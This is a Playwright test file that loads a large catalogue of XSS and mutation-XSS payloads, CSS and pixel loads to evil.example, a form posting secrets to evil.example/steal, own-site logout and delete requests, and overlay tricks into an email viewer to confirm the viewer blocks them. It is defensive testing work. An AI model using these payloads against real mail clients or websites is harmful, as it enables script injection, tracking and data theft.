// Shows hostile and difficult emails in a real browser, through the real viewer, under the site's real
// policy. Run with: npx playwright test tests/e2e/email-body.spec.ts

import { createServer, type Server } from 'node:http';
import { createRequire } from 'node:module';
import type { AddressInfo } from 'node:net';
import { fileURLToPath } from 'node:url';
import { expect, test, type Browser, type BrowserContext, type Frame, type Page } from '@playwright/test';
import { build } from 'esbuild';

test.describe.configure({ mode: 'parallel' });

const repo = fileURLToPath(new URL('../..', import.meta.url));
const load = createRequire(import.meta.url);
const dot = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAoAAAAKCAYAAACNMs+9AAAAFUlEQVR42mNk+M9Qz0AEYBxVSF+FABJADveWkH6oAAAAAElFTkSuQmCC', 'base64');

/* The site */

// A small copy of the reading screen: the real styles and the real viewer. `hit` is the alarm: every
// attack tries to call it.
const SCREEN = `
import './app/globals.css';
import './app/screens.css';
import { createElement as h, useState } from 'react';
import { createRoot } from 'react-dom/client';
import { EmailBody } from './components/EmailBody.tsx';
window.hits = [];
window.hit = (name) => window.hits.push(String(name));
let shown = 0;
function Screen() {
  const [mail, setMail] = useState(null);
  const [held, setHeld] = useState(0);
  window.show = (next) => { setHeld(0); setMail({ key: ++shown, attachments: [], pictures: false, ...next }); };
  window.change = (next) => setMail((old) => ({ ...old, ...next }));
  window.held = held;
  return h('div', { className: 'app', 'data-reading': '' },
    h('nav', { className: 'side' }), h('section', { className: 'pane list-pane' }),
    h('section', { className: 'pane read-pane' }, h('div', { className: 'reader', tabIndex: -1 },
      h('header', { className: 'reader-head' }, h('h2', null, 'Subject'), h('a', { id: 'above', href: '#above' }, 'Above')),
      h('div', { id: 'viewer' }, mail && h(EmailBody, { key: mail.key, html: mail.html, attachments: mail.attachments, pictures: mail.pictures, onHeldBack: setHeld })),
      h('p', { id: 'below' }, h('button', { id: 'reply' }, 'Reply')))));
}
createRoot(document.getElementById('root')).render(h(Screen));
`;
// The same alarm, and a frame without any protection.
const OPEN = `<!DOCTYPE html><title>Open</title><script>
window.hits = []; window.hit = (name) => window.hits.push(String(name));
window.show = ({ html }) => { const frame = document.createElement('iframe'); frame.style = 'width:380px;height:700px'; frame.srcdoc = html; document.body.append(frame); };
</script><body>`;

interface Site {
  url: string;
  asked: string[]; // everything but the page itself
  close(): Promise<void>;
}

async function startSite(): Promise<Site> {
  const screen = await build({
    stdin: { contents: SCREEN, resolveDir: repo, loader: 'js' }, bundle: true, write: false, outdir: 'out', format: 'iife', minify: true, jsx: 'automatic',
    define: { 'process.env.NODE_ENV': '"production"' }, loader: { '.woff2': 'dataurl', '.woff': 'dataurl' },
  });
  const file = (end: string) => screen.outputFiles.find(({ path }) => path.endsWith(end))!.text;
  const [script, styles] = [file('.js'), file('.css')];
  const policy = await sitePolicy();
  const asked: string[] = [];
  const server: Server = createServer((request, response) => {
    const send = (type: string, body: string | Buffer) => response.setHeader('content-type', type).end(body);
    response.setHeader('x-content-type-options', 'nosniff').setHeader('referrer-policy', 'no-referrer').setHeader('cross-origin-opener-policy', 'same-origin');
    if (request.url === '/open') return send('text/html', OPEN);
    if (request.url === '/app.js') return send('text/javascript', script);
    if (request.url === '/app.css') return send('text/css', styles);
    if (request.url === '/') {
      const { text, nonce } = policy();
      response.setHeader('content-security-policy', text).setHeader('x-frame-options', 'DENY').setHeader('set-cookie', 'session=secret; Path=/; HttpOnly; SameSite=Lax');
      return send('text/html; charset=utf-8', `<!DOCTYPE html><html lang="en-GB"><meta name="viewport" content="width=device-width,initial-scale=1"><title>One Inbox</title><link rel="stylesheet" href="/app.css"><body><div id="root"></div><script nonce="${nonce}" src="/app.js"></script>`);
    }
    asked.push(`${request.method} ${request.url}`);
    if (/^\/x\b/.test(request.url!)) return void response.writeHead(404).end(); // <img src=x onerror=...> needs it to fail
    return send('image/png', dot);
  });
  await new Promise<void>((done) => server.listen(0, '127.0.0.1', done));
  return {
    url: `http://127.0.0.1:${(server.address() as AddressInfo).port}/`,
    asked,
    close: () => new Promise((done) => {
      server.closeAllConnections();
      server.close(() => done());
    }),
  };
}

/** What proxy.ts really sends, not a copy that could fall behind. */
async function sitePolicy(): Promise<() => { text: string; nonce: string }> {
  const built = await build({ entryPoints: [`${repo}/proxy.ts`], bundle: true, write: false, platform: 'node', format: 'cjs', external: ['next/server'] });
  const loaded = { exports: {} as { proxy(request: unknown): Response } };
  new Function('module', 'exports', 'require', built.outputFiles[0]!.text)(loaded, loaded.exports, load);
  const { NextRequest } = load('next/server') as { NextRequest: new (url: string) => unknown };
  return () => {
    const text = loaded.exports.proxy(new NextRequest('https://inbox.example/')).headers.get('content-security-policy')!;
    return { text, nonce: /'nonce-([^']+)'/.exec(text)![1]! };
  };
}

let site: Site;
test.beforeAll(async () => {
  site = await startSite();
});
test.afterAll(async () => {
  await site.close();
});

const PHONE = { viewport: { width: 390, height: 844 }, deviceScaleFactor: 2, isMobile: true, hasTouch: true };
const COMPUTER = { viewport: { width: 1280, height: 860 } };

interface Watched {
  page: Page;
  context: BrowserContext;
  asked: { url: string; kind: string; referer: string | undefined }[]; // by the browser, whether it got an answer or not
  tabs: string[]; // opened from an email
  noise: string[]; // questions, errors and refusals
}

async function openSite(browser: Browser, screen: object, path = ''): Promise<Watched> {
  const context = await browser.newContext(screen);
  const page = await context.newPage();
  const watched: Watched = { page, context, asked: [], tabs: [], noise: [] };
  // The internet, as an attacker would like it: whatever is asked for comes back with more trouble in it.
  await context.route((url) => url.hostname !== '127.0.0.1', (route) => {
    const kind = route.request().resourceType();
    if (kind === 'script') return route.fulfill({ contentType: 'text/javascript', body: "top.hit('script from the internet')" });
    if (kind === 'stylesheet') return route.fulfill({ contentType: 'text/css', body: '*{background:url(https://evil.example/from-css)}' });
    if (kind === 'document') return route.fulfill({ contentType: 'text/html', body: "<title>Elsewhere</title><script>try{top.hit('page from the internet')}catch{}</script>" });
    return route.fulfill({ contentType: 'image/png', body: dot });
  });
  await page.goto(site.url + path);
  await page.waitForFunction(() => 'show' in window);
  context.on('request', (request) => {
    if (/^about:/.test(request.url())) return;
    let isOwn = false;
    try {
      isOwn = request.frame().page() === page;
    } catch {
      // A tab that is only just opening
    }
    if (isOwn) watched.asked.push({ url: request.url(), kind: request.resourceType(), referer: request.headers().referer });
    else if (request.isNavigationRequest()) watched.tabs.push(request.url());
  });
  page.on('dialog', (dialog) => {
    watched.noise.push(`dialog: ${dialog.message()}`);
    void dialog.dismiss();
  });
  page.on('pageerror', (error) => watched.noise.push(`error: ${error.message}`));
  page.on('console', (message) => {
    // A <base> is refused twice. This is from the first time, in the document the cleaning throws away.
    if (!message.text().startsWith("Setting the document's base URI")) watched.noise.push(`${message.type()}: ${message.text()}`);
  });
  return watched;
}

interface Mail {
  html: string;
  attachments?: { id: string; name: string; contentType: string; size: number; isInline: boolean; contentId: string | null; url: string }[];
  pictures?: boolean;
}

async function show(page: Page, mail: Mail, wait = 60): Promise<Frame> {
  const number = (await page.evaluate(() => document.querySelector('iframe')?.contentDocument?.documentElement.dataset.oiPage)) ?? '';
  await page.evaluate((next) => (window as any).show(next), mail);
  await isShown(page, number);
  await page.waitForTimeout(wait);
  return page.frames().find((frame) => frame !== page.mainFrame())!;
}

async function isShown(page: Page, before = ''): Promise<void> {
  await page.waitForFunction((old) => {
    const frame = document.querySelector('iframe');
    const inside = frame?.contentDocument;
    return frame?.style.visibility === 'visible' && inside?.readyState !== 'loading' && inside?.documentElement.dataset.oiPage && inside.documentElement.dataset.oiPage !== old;
  }, before);
}

/* What may be in the frame at all, written out again here so that a mistake in the viewer's own list shows */

const TAGS = 'HTML HEAD META TITLE BASE STYLE BODY DETAILS SUMMARY A ABBR ACRONYM ADDRESS AREA ARTICLE ASIDE B BDI BDO BIG BLOCKQUOTE BR CAPTION CENTER CITE CODE COL COLGROUP DD DEL DFN DIR DIV DL DT EM FIGCAPTION FIGURE FONT FOOTER H1 H2 H3 H4 H5 H6 HEADER HR I IMG INS KBD LI MAIN MAP MARK MENU NAV NOBR OL P PRE Q RP RT RUBY S SAMP SECTION SMALL SPAN STRIKE STRONG SUB SUP TABLE TBODY TD TFOOT TH THEAD TIME TR TT U UL VAR WBR';
const ATTRIBUTES = 'align alt background bgcolor border cellpadding cellspacing class clear cols colspan coords content decoding dir face height hidden href hspace http-equiv id lang name noshade nowrap open referrerpolicy rel role rowspan scope shape size span src start style target title type usemap valign value vspace width charset';

function audit(page: Page, pictures: boolean): Promise<string[]> {
  return page.evaluate(({ tags, attributes, pictures }) => {
    const wrong: string[] = [];
    const frame = document.querySelector('iframe')!;
    const inside = frame.contentDocument!;
    if (frame.getAttribute('sandbox') !== 'allow-same-origin allow-popups allow-popups-to-escape-sandbox') wrong.push('sandbox');
    if (window.length !== 1 || inside.defaultView!.length !== 0) wrong.push('a frame in a frame');
    const first = inside.head.firstElementChild!;
    if (first.getAttribute('http-equiv') !== 'Content-Security-Policy' || !first.getAttribute('content')!.startsWith("default-src 'none'; img-src data:")) wrong.push('policy');
    if (inside.querySelectorAll('meta').length !== 5 || inside.querySelectorAll('base[href],link').length || inside.head.querySelectorAll('style').length !== 3 || inside.body.querySelector('style,meta,base,title')) wrong.push('head');
    const loads = (css: string) => [...css.matchAll(/url\(\s*["']?([^"')]*)/gi)].some(([, url]) => !/^data:image\/|^$/.test(url!) && !(pictures && url!.startsWith('https://')) && !url!.startsWith(`${location.origin}/api/messages/m1/attachments/`));
    for (const element of inside.querySelectorAll<HTMLElement>('*')) {
      const name = `<${element.nodeName}>`;
      if (element.namespaceURI !== 'http://www.w3.org/1999/xhtml' || !tags.includes(element.nodeName)) wrong.push(name);
      for (const { name: attribute, value } of element.attributes) {
        if (!attributes.includes(attribute) && !/^(?:data-oi-[a-z]+|aria-[a-z]+)$/.test(attribute)) wrong.push(`${name} ${attribute}`);
        if (/^\s*(?:javascript|vbscript|data:text)/i.test(value) && attribute !== 'alt' && attribute !== 'title') wrong.push(`${name} ${attribute}=${value}`);
      }
      const position = getComputedStyle(element).position;
      if (position !== 'static' && position !== 'relative') wrong.push(`${name} position ${position}`);
      if (loads(element.getAttribute('style') ?? '') || (element.nodeName === 'STYLE' && loads(element.textContent ?? ''))) wrong.push(`${name} loads something`);
      if (element.hasAttribute('background') && !(pictures && element.getAttribute('background')!.startsWith('https://'))) wrong.push(`${name} background`);
    }
    for (const link of inside.querySelectorAll<HTMLAnchorElement>('a,area')) {
      const url = new URL(link.href);
      if (!/^(?:https?|mailto|tel):$/.test(url.protocol) || url.hostname === location.hostname) wrong.push(`link to ${link.href}`);
      if (link.target !== '_blank' || link.rel !== 'noopener noreferrer' || link.title !== link.getAttribute('href')) wrong.push('link without protection');
    }
    for (const img of inside.images) {
      const src = img.getAttribute('src')!;
      if (!/^data:image\//.test(src) && !(pictures && src.startsWith('https://')) && !src.startsWith(`${location.origin}/api/messages/m1/attachments/`)) wrong.push(`picture ${src}`);
    }
    return wrong;
  }, { tags: TAGS.split(' '), attributes: ATTRIBUTES.split(' '), pictures });
}

/** Everything around the email. */
function surroundings(page: Page): Promise<unknown> {
  return page.evaluate(() => {
    const copy = document.documentElement.cloneNode(true) as HTMLElement;
    copy.querySelector('#viewer')!.replaceChildren();
    const style = (query: string) => {
      const element = document.querySelector(query)!;
      const { color, display, font, backgroundColor, visibility, position } = getComputedStyle(element);
      return [color, display, font, backgroundColor, visibility, position, Math.round(element.getBoundingClientRect().left), Math.round(element.getBoundingClientRect().width)].join();
    };
    const { left, right } = document.querySelector('iframe')!.getBoundingClientRect();
    return {
      html: copy.outerHTML, title: document.title, url: location.href, cookie: document.cookie, history: history.length, frames: window.length,
      names: Object.getOwnPropertyNames(window).filter((name) => !/^\d+$/.test(name)).sort().join(), stored: JSON.stringify([{ ...localStorage }, { ...sessionStorage }]),
      styles: ['body', '.reader', 'h2', '#below', '#reply'].map(style), width: document.documentElement.scrollWidth, frame: [left, right],
    };
  });
}

/* The attacks */

const X = 'top.hit(1)';
const IMG = `<img src=x onerror=${X}>`;
const WEB = 'https://evil.example/';
const b64 = (text: string) => Buffer.from(text).toString('base64');

// Things that run
const RUN: Record<string, string> = {
  'script': `<script>${X}</script>`,
  'script from elsewhere': `<script src=${WEB}x.js></script>`,
  'script in pieces': `<scr<script>ipt>${X}</scr</script>ipt><script>${X}</script >`,
  'script, slash instead of space': `<script/x>${X}</script\t\n bar>`,
  'module script': `<script type=module>${X}</script>`,
  'picture error': IMG,
  'picture error, encoded': `<img src=x onerror="&#116;&#x6f;p.hit(1)">`,
  'picture error, slashes': `<img/src="x"/onerror=${X}>`,
  'picture load': `<img src="data:image/gif;base64,R0lGODlhAQABAAAAACw=" onload=${X} onerror=${X}>`,
  'body load': `<body onload=${X}>hello`,
  'body page show': `<body onpageshow=${X}>hello`,
  'details toggle': `<details open ontoggle=${X}><summary>a</summary>b</details>`,
  'video source error': `<video><source onerror=${X} src=x></video>`,
  'audio error': `<audio src=x onerror=${X}>`,
  'focus on an input': `<input autofocus onfocus=${X}>`,
  'focus on a paragraph': `<p tabindex=1 autofocus onfocus=${X}>x`,
  'focus on a select': `<select autofocus onfocus=${X}><option>x</select>`,
  'animation start': `<style>@keyframes x{from{left:0}to{left:1px}}</style><p style="animation:x 1s" onanimationstart=${X}>x`,
  'transition': `<style>p{opacity:0;transition:opacity .01s}p:hover,body p{opacity:1}</style><p onmouseover=${X} onclick=${X} onpointerdown=${X} style="font-size:90px">press me`,
  'marquee': `<marquee onstart=${X}>x</marquee>`,
  'svg load': `<svg onload=${X}>`,
  'svg script': `<svg><script>${X}</script></svg>`,
  'svg script, encoded': `<svg><script>&#116;op.hit(1)</script></svg>`,
  'svg animation': `<svg><animate onbegin=${X} attributeName=x dur=1s>`,
  'svg set href': `<svg><a><set attributeName=href to="javascript:${X}"/><text y=40 font-size=40>press me</text></a></svg>`,
  'svg link': `<svg><a xlink:href="javascript:${X}"><text y=40 font-size=40>press me</text></a></svg>`,
  'svg use': `<svg><use href="data:image/svg+xml;base64,${b64(`<svg xmlns="http://www.w3.org/2000/svg" id="x"><script>${X}</script></svg>`)}#x"/></svg>`,
  'svg foreign html': `<svg><foreignObject><iframe srcdoc="<script>top.hit(1)</script>"></iframe>${IMG}</foreignObject></svg>`,
  'math': `<math><mtext>${IMG}</mtext></math>`,
  'frame with script address': `<iframe src="javascript:${X}"></iframe>`,
  'frame in a frame': `<iframe srcdoc="&lt;script&gt;top.hit(1)&lt;/script&gt;"></iframe>`,
  'object with script address': `<object data="javascript:${X}"></object>`,
  'object with a page': `<object type="text/html" data="data:text/html,<script>top.hit(1)</script>"></object>${IMG}`,
  'embed': `<embed src="data:image/svg+xml;base64,${b64(`<svg xmlns="http://www.w3.org/2000/svg" onload="${X}"/>`)}">${IMG}`,
  'frameset': `<frameset onload=${X}><frame src="javascript:${X}"></frameset>`,
  'refresh to a script': `<meta http-equiv=refresh content="0;url=javascript:${X}">${IMG}`,
  'a policy of its own': `<meta http-equiv=Content-Security-Policy content="script-src * 'unsafe-inline'">${IMG}`,
  'closed comment': `<!--><img src=x onerror=${X}>-->`,
  'oddly closed comment': `<!-- --!><img src=x onerror=${X}>-->`,
  'conditional comment': `<!--[if gte IE 4]><script>${X}</script><![endif]--><![if !mso]>${IMG}<![endif]>`,
  'cdata': `<div><![CDATA[><img src=x onerror=${X}>]]></div>`,
  'svg cdata': `<svg><![CDATA[><image xlink:href="]]>${IMG}//"></svg>`,
  'noscript': `<noscript><p title="</noscript>${IMG}">`,
  'title': `<title><p title="</title>${IMG}">`,
  'textarea': `<textarea><p title="</textarea>${IMG}">`,
  'xmp': `<xmp><p title="</xmp>${IMG}">`,
  'noembed': `<noembed><p title="</noembed>${IMG}">`,
  'iframe text': `<iframe><p title="</iframe>${IMG}">`,
  'style end in an attribute': `<style><p title="</style>${IMG}">`,
  'style end in a string': `<style>p{content:"</style>${IMG}"}</style>`,
  'style in svg': `<svg><style><img title="</style>${IMG}"></style></svg>`,
  'mutation: mglyph': `<form><math><mtext></form><form><mglyph><style></math>${IMG}`,
  'mutation: table in math': `<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=${X}&gt;">${IMG}`,
  'mutation: annotation': `<svg><annotation-xml><foreignobject><style><!--</style><p id="--><img src=1 onerror=${X}>">${IMG}`,
  'mutation: svg paragraph': `<svg></p><style><a id="</style><img src=1 onerror=${X}>">`,
  'mutation: deep nesting': `${'<div>'.repeat(508)}<svg><foreignobject><style><!--</style><img title="--><img src=x onerror=${X}>">${IMG}`,
  'mutation: select': `<select><template><style><!--</style><a rel="--></style></template></select>${IMG}">`,
  'template': `<div><template shadowrootmode=open>${IMG}</template></div>${IMG}`,
  'properties replaced': `<form id=documentElement><input name=attributes><input name=parentNode><input name=nodeName></form><img name=body><img name=querySelectorAll><img name=defaultView>${IMG}`,
  'zero bytes': `<img src=x on\0error=${X}><scr\0ipt>${X}</scr\0ipt><img src=x \0 onerror=${X}>`,
  'our own marks': `<details data-oi-earlier open ontoggle=${X}><div data-oi-part=design data-oi-page=1 data-oi-wide data-oi-scale=9>x</div></details>`,
  'custom element': `<x-y onfocus=${X} tabindex=1 autofocus contenteditable>x</x-y>`,
};
// Links that run something when they are pressed
for (const [name, address] of Object.entries({
  plain: `javascript:${X}`, 'mixed case': `JaVaScRiPt:${X}`, 'tab inside': `java&#9;script:${X}`, 'line break inside': `java&NewLine;script&colon;${X}`,
  'control character first': `&#1;javascript:${X}`, encoded: `&#106;&#97;vascript:${X}`, 'after a comment': `javascript://x.example/%0a${X}`,
})) RUN[`script link, ${name}`] = `<a href="${address}" target="_self" style="font-size:80px">press me</a>`;
RUN['script link in an image map'] = `<img usemap=#m width=300 height=300 src="data:image/gif;base64,R0lGODlhAQABAAAAACw="><map name=m><area shape=rect coords=0,0,300,300 target=_self href="javascript:${X}"></map>`;
RUN['button that runs'] = `<form><button formaction="javascript:${X}" style="font-size:80px">press me</button></form>`;

// Things that load. PIC stands for a picture's address
const PIC = `${WEB}pixel.png`;
const css = (declaration: string) => `<style>.x,.x::before{${declaration};display:block;width:90px;height:90px}</style><div class=x>x</div>`;
const LOAD: Record<string, string> = {
  'picture': `<img src=${PIC}>`,
  'picture over http': '<img src=http://evil.example/pixel.png>',
  'picture without a scheme': '<img src=//evil.example/pixel.png><img src="\\\\evil.example\\pixel.png">',
  'srcset': `<img srcset="${PIC} 1x, ${PIC}?2 2x">`,
  'picture source': `<picture><source srcset=${PIC}><img src=data:,></picture>`,
  'input picture': `<input type=image src=${PIC}>`,
  'video poster': `<video poster=${PIC} src=${WEB}v.mp4 autoplay></video>`,
  'audio and track': `<audio src=${WEB}a.mp3 autoplay></audio><video src=${WEB}v.mp4 preload=auto><track default src=${WEB}t.vtt></video>`,
  'svg image': `<svg><image href=${PIC} width=50 height=50 /></svg>`,
  'svg filter': `<svg><filter id=f><feImage href=${PIC} /></filter><rect filter="url(#f)" width=50 height=50 /></svg>`,
  'frame': `<iframe src=${WEB}page></iframe>`,
  'object and embed': `<object data=${WEB}o></object><embed src=${WEB}e>`,
  'body background': `<body background=${PIC}>x`,
  'table backgrounds': `<table background=${PIC}><tr><td background=${PIC}?td>x</table>`,
  'stylesheet': `<link rel=stylesheet href=${WEB}s.css>`,
  'preload and friends': `<link rel=preload as=image href=${PIC}><link rel=prefetch href=${WEB}p><link rel=modulepreload href=${WEB}m.js><link rel=preconnect href=${WEB}><link rel=icon href=${PIC}><link rel=manifest href=${WEB}m>`,
  'refresh': `<meta http-equiv=refresh content="0;url=${WEB}page">`,
  'base address': `<base href=${WEB}><img src=pixel.png><a href=page>x</a>`,
  'form sent by a script-free button': `<form action=${WEB}steal target=_self><input name=a value=secret><button style="font-size:80px">press me</button></form>`,
  'style attribute': `<div style="background:url(${PIC});height:50px">x</div>`,
  'style attribute, quotes and spaces': `<div style="background-image: URL( '${PIC}' );height:50px">x</div>`,
  'css': css(`background:url(${PIC})`),
  'css with escapes': css(`background:\\75\\72\\6c(${PIC})`),
  'css with an escape and a space': css(`background:u\\72 l("${PIC}")`),
  'css address in escapes': css('background:url(\\68ttps://evil.example/pixel.png)'),
  'css image-set': css(`background:image-set("${PIC}" 1x)`),
  'css prefixed image-set': css(`background:-webkit-image-set(url(${PIC}) 1x)`),
  'css cross-fade': css(`background:-webkit-cross-fade(url(${PIC}),url(${PIC}?2),50%)`),
  'css variable': css(`--x:url(${PIC});background:var(--x)`),
  'css content': css(`content:url(${PIC})`),
  'css list': `<ul><li style="list-style:url(${PIC})">x</ul>`,
  'css border': css(`border:9px solid;border-image:url(${PIC}) 1`),
  'css mask': css(`-webkit-mask-image:url(${PIC});mask:url(${PIC}?2)`),
  'css filter and clip': css(`filter:url(${WEB}f.svg#f);clip-path:url(${WEB}c.svg#c)`),
  'css shape': css(`float:left;shape-outside:url(${PIC})`),
  'css pointer': css(`cursor:url(${PIC}),auto`),
  'css import': `<style>@import "${WEB}a.css";@import url(${WEB}b.css) screen;@\\69mport "${WEB}c.css";</style>x`,
  'css import after a comment mark': `<style><!-- @import "${WEB}a.css"; --></style>x`,
  'css font': `<style>@font-face{font-family:f;src:url(${WEB}f.woff2)}p{font-family:f}</style><p>x`,
  'css in media': `<style>@media all{@supports (color:red){.x{background:url(${PIC})}}}</style><div class=x>x</div>`,
  'css in layer and container': `<style>@layer a{.x{background:url(${PIC})}}@container (width>0){.x{background:url(${PIC}?2)}}</style><div class=x>x</div>`,
  'css nested': `<style>body{& .x{background:url(${PIC})}}</style><div class=x>x</div>`,
  'css property': `<style>@property --y{syntax:"<image>";inherits:true;initial-value:url(${PIC})}.x{background:var(--y)}</style><div class=x>x</div><img src=${PIC}>`,
  'css after a broken string': `<style>a{content:"\n}.x{background:url(${PIC})}</style><div class=x>x</div>`,
  'css after a broken bracket': `<style>a{width:calc(1px}.x{}</style><style>.x{background:url(${PIC})}</style><div class=x>x</div>`,
  'css hover': `<style>div:hover,div{background:url(${PIC})}</style><div style="height:300px">x</div>`,
  'css in svg': `<svg><style>*{background:url(${PIC})}</style></svg><p>x`,
  'css comment inside the word': css(`background:url/**/(${PIC});background:url(${PIC}/**/)`),
  // This site's own addresses. Opening one of them can do something
  'own address as a picture': '<img src="/api/logout"><img src="api/logout">',
  'own whole address as a picture': '<img src="OWNapi/logout">',
  'own address in css': '<div style="background:url(/api/logout)">x</div><div style="background:url(OWNapi/logout)">x</div>',
  'own address behind a link': '<a href="OWNapi/logout" target=_self style="font-size:80px">press me</a>',
  'own address behind a short link': '<a href="/api/logout" target=_self style="font-size:80px">press me</a>',
  'own form': '<form action="/api/accounts/delete" method=post target=_self><button style="font-size:80px">press me</button></form>',
  'own address through cid': '<img src="cid:../../logout"><img src="/api/messages/other/attachments/1">',
};
// Things that get in the way
const DISTURB: Record<string, string> = {
  'sheet over everything': '<div style="position:fixed;inset:0;z-index:2147483647;background:red">x</div><div style="position:absolute;top:-900px;left:-900px;width:9000px;height:9000px;background:red">x</div>',
  'sticky and pulled out': '<div style="position:sticky;top:0;margin:-500px;padding:900px;background:red">x</div>',
  'as tall as the frame and a bit': '<style>html,body{height:100%!important}div{height:calc(100vh + 50px);min-height:110%}</style><div>x</div>',
  'enormous': '<div style="height:99999999px;width:99999999px">x</div>',
  'frame styles changed': '<style>html,body{display:none!important;position:fixed!important;margin-top:4000px!important;zoom:9}:root{--smallest:900px;--side:900px}</style>x',
  'no touching': '<style>*{touch-action:none!important;overscroll-behavior:none!important;user-select:none!important;pointer-events:none!important}</style>x',
  'comes back in the other direction': '<body dir=rtl style="direction:rtl;writing-mode:vertical-rl">x',
  'link with a trap in its name': '<a href="https://evil.example/" target="_top" rel=opener>https://bank.example/</a>',
  'link to the page itself': '<a href="#root" target=_parent>x</a><a href="about:blank" target=_top>y</a><a href="data:text/html,x" target=_top>z</a><a href="blob:https://x.example/1">b</a><a href="file:///etc/passwd">f</a><a href="intent://x">i</a>',
};

const all = [...Object.entries(RUN).map((one) => ['runs', ...one]), ...Object.entries(LOAD).map((one) => ['loads', ...one]), ...Object.entries(DISTURB).map((one) => ['disturbs', ...one])] as [string, string, string][];

/** Everywhere a person might press. */
async function press(page: Page, isPhone: boolean): Promise<void> {
  const box = (await page.locator('iframe').boundingBox())!;
  const bottom = Math.min(box.y + box.height, 700);
  for (const x of [30, 90, 200]) for (let y = box.y + 12; y < bottom; y += 45) {
    if (isPhone) await page.touchscreen.tap(box.x + x, y);
    else await page.mouse.click(box.x + x, y);
  }
  for (const key of ['Tab', 'Enter', 'Tab', 'Enter']) await page.keyboard.press(key);
}

for (const [device, screen] of [['phone', PHONE], ['computer', COMPUTER]] as const) {
  test.describe(device, () => {
    for (const [kind, name, source] of all) {
      test(`${kind}: ${name}`, async ({ browser }) => {
        const html = source.replaceAll('OWN', site.url);
        const { page, context, asked, tabs, noise } = await openSite(browser, screen);
        await show(page, { html: '<p>Hello</p>' });
        const before = await surroundings(page);
        const ownBefore = site.asked.length;

        const checkQuiet = async (what: string, pictures: boolean) => {
          expect(await page.evaluate(() => (window as any).hits), `${what}: nothing ran`).toEqual([]);
          expect(noise, `${what}: nothing even tried to`).toEqual([]);
          const requests = asked.filter(({ url, kind: type }) => !(pictures && type === 'image' && url.startsWith('https://') && !url.includes('127.0.0.1')));
          expect(requests, `${what}: nothing was loaded`).toEqual([]);
          expect(site.asked.length, `${what}: the site was not asked for anything`).toBe(ownBefore);
          expect(await surroundings(page), `${what}: the page around is the same`).toEqual(before);
          expect(await audit(page, pictures), `${what}: only what is allowed is in the frame`).toEqual([]);
        };

        await show(page, { html: `<p>Hello</p>${html}` }, 120);
        await checkQuiet('shown', false);
        await press(page, screen === PHONE);
        await page.waitForTimeout(60);
        await page.evaluate(() => (document.activeElement as HTMLElement).blur());
        await checkQuiet('pressed', false);
        for (const tab of tabs) expect(tab, 'only the web opens, never this site').toMatch(/^https:\/\/evil\.example\//);

        await show(page, { html: `<p>Hello</p>${html}`, pictures: true }, 120);
        await checkQuiet('with pictures', true);
        await context.close();
      });
    }
  });
}

test('the attacks are real: without the viewer they do what they say', async ({ browser }) => {
  test.setTimeout(120_000);
  const harmless: string[] = [];
  for (const [kind, name, source] of all) {
    if (kind === 'disturbs') continue;
    const { page, context, asked, noise } = await openSite(browser, COMPUTER, 'open');
    await page.evaluate((html) => (window as any).show({ html }), source.replaceAll('OWN', site.url));
    await page.waitForTimeout(90);
    const isDone = async () => (kind === 'runs' ? noise.length + (await page.evaluate(() => (window as any).hits?.length ?? 1)) > 0 : asked.length > 0);
    if (!(await isDone())) {
      await page.mouse.click(60, 60);
      await page.waitForTimeout(90);
    }
    if (!(await isDone())) harmless.push(`${kind}: ${name}`);
    await context.close();
  }
  console.log(`${all.filter(([kind]) => kind !== 'disturbs').length - harmless.length} attacks work without the viewer; these don't in this browser: ${harmless.join('; ') || 'none'}`);
  expect(harmless.length).toBeLessThan(20);
});

/* Ordinary emails */

const line = 'The café is open until half past four and the garden is full of begonias, so come and see us. ';
const wide = `<body bgcolor="#f4f4f4"><table width="100%"><tr><td align="center"><table width="700" cellpadding="0" cellspacing="0" style="background:#fff"><tr><td colspan="2" style="background:#123456;color:#fff;font:24px Arial;padding:20px">Winter sale</td></tr>
  <tr><td width="350" style="font:12px/16px Arial;padding:10px;color:#333">${line}</td><td width="350" style="font:12px/16px Arial;padding:10px;color:#333"><img src="https://img.shop.example/lamp.jpg" width="330" height="200" alt="A lamp"></td></tr><tr><td colspan="2" style="font:9px Arial;color:#666">Small print</td></tr></table></td></tr></table>`;
const outlook = `<html><head><style>P {margin:0}</style></head><body dir="ltr"><div style="font-family:Calibri,sans-serif;font-size:12pt;color:rgb(0,0,0);background-color:rgb(255,255,255)">See you on Friday.</div>
  <div id="appendonsend"></div><hr style="display:inline-block;width:98%"><div id="divRplyFwdMsg" dir="ltr"><font face="Calibri" style="font-size:11pt" color="#000000"><b>From:</b> Priya &lt;priya@mail.example&gt;<br><b>Sent:</b> 3 March<br><b>To:</b> Sam<br><b>Subject:</b> Friday</font></div><div style="color:#000000">Are you coming?</div>`;
const words = `<div>Hi Sam,<br><br>Two  spaces, and see https://pub.example/menu or write to priya@mail.example<br><br>Priya<br><br>On 3 March 2026 at 10:22, Sam wrote:<br>&gt; Are you coming?<br>&gt; Sam</div>`;

/** No sideways scrolling anywhere, and no part of the email cut off below. */
async function expectFits(page: Page): Promise<void> {
  const found = await page.evaluate(() => {
    const inside = document.querySelector('iframe')!.contentDocument!;
    const pane = document.querySelector('.read-pane')!;
    return { page: document.documentElement.scrollWidth - document.documentElement.clientWidth, pane: pane.scrollWidth - pane.clientWidth, below: inside.documentElement.scrollHeight - document.querySelector('iframe')!.clientHeight };
  });
  expect(found.page).toBeLessThanOrEqual(0);
  expect(found.pane).toBeLessThanOrEqual(0);
  expect(found.below).toBeLessThanOrEqual(1);
}

const partScale = (page: Page) => page.evaluate(() => Number(document.querySelector('iframe')!.contentDocument!.querySelector<HTMLElement>('[data-oi-part]')!.dataset.oiScale ?? 1));

test('a wide design is made smaller on a phone and left alone on a computer', async ({ browser }) => {
  const phone = await openSite(browser, PHONE);
  await show(phone.page, { html: wide });
  expect(await partScale(phone.page)).toBeLessThan(0.6);
  await expectFits(phone.page);
  const small = await phone.page.evaluate(() => {
    const cells = [...document.querySelector('iframe')!.contentDocument!.querySelectorAll('td')];
    return parseFloat(getComputedStyle(cells.find((cell) => cell.textContent === 'Small print')!).fontSize);
  });
  expect(small * (await partScale(phone.page)), 'small print, as it is on the screen').toBeGreaterThan(10);
  // Turned on its side and back
  await phone.page.setViewportSize({ width: 740, height: 360 });
  await expect.poll(() => partScale(phone.page)).toBeGreaterThan(0.9);
  await expectFits(phone.page);
  await phone.page.setViewportSize({ width: 390, height: 844 });
  await expect.poll(() => partScale(phone.page)).toBeLessThan(0.6);
  await expectFits(phone.page);
